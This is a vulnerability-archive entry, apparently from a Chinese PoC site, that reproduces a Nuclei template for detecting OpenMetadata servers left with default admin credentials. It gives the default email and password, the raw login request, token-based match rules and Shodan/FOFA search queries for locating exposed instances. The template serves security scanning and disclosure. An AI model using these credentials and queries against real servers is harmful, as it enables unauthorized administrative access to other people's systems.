---
title: 'openmetadata-default-login: OpenMetadata - Default Login'
cve: ''
severity: 高危
type: ''
vendor: open-metadata
product: openmetadata-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmetadata/openmetadata-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-VJ8M6iW_cgBTS6kvUOwDXiIRiZTvdh7ZZepicNmWMuZpnzbOG3eltBTuhxv2H84H9QtqsrknTC9aZHaPC1FX5G2JA
references:
- https://docs.open-metadata.org/v1.12.x/deployment/security/basic-auth
- https://github.com/open-metadata/OpenMetadata/discussions/14073
- https://docs.open-metadata.org/v1.12.x/quick-start/local-docker-deployment
- https://s4e.io/tools/openmetadata-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmetadata/openmetadata-default-login.yaml
- https://docs.open-metadata.org/v1.12.x/deployment/security/configuration-parameters
- https://atlan.com/openmetadata-setup/
- https://github.com/open-metadata/OpenMetadata/issues/15518
---

# openmetadata-default-login: OpenMetadata - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-VJ8M6iW_cgBTS6kvUOwDXiIRiZTvdh7ZZepicNmWMuZpnzbOG3eltBTuhxv2H84H9QtqsrknTC9aZHaPC1FX5G2JA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：openmetadata-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenMetadata server enables default admin credentials. An attacker can execute unauthorized operations.

## PoC

```yaml
id: openmetadata-default-login

info:
  name: OpenMetadata - Default Login
  author: icarot
  severity: high
  description: |
    OpenMetadata server enables default admin credentials. An attacker can execute unauthorized operations.
  reference:
    - https://github.com/open-metadata/OpenMetadata
  classification:
    cpe: cpe:2.3:a:open-metadata:openmetadata:1.7.0:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: open-metadata
    product: openmetadata
    fofa-query: title="OpenMetadata"
    shodan-query: title:"OpenMetadata"
  tags: openmetadata,default-login,misconfig,vuln

variables:
  username: admin@open-metadata.org
  password: admin

http:
  - raw:
      - |
        POST /api/v1/users/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"email":"{{username}}","password": "{{base64("{{password}}")}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"accessToken":'
          - '"refreshToken":'
          - '"expiryDuration":'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009f98b005b40b7fd427892b1d8fbd06f9a4796e197a73c5e0dc8372051dedf29b02200f85cbd2bef8031cc2f7585ea0e358c067c319d4da5794adfbc6c0731b829760:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openmetadata-default-login-openmetadata-default-login.yaml`](../../pocs/2025/2025_openmetadata-default-login-openmetadata-default-login.yaml)


## 参考链接

- https://docs.open-metadata.org/v1.12.x/deployment/security/basic-auth
- https://github.com/open-metadata/OpenMetadata/discussions/14073
- https://docs.open-metadata.org/v1.12.x/quick-start/local-docker-deployment
- https://s4e.io/tools/openmetadata-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmetadata/openmetadata-default-login.yaml
- https://docs.open-metadata.org/v1.12.x/deployment/security/configuration-parameters
- https://atlan.com/openmetadata-setup/
- https://github.com/open-metadata/OpenMetadata/issues/15518
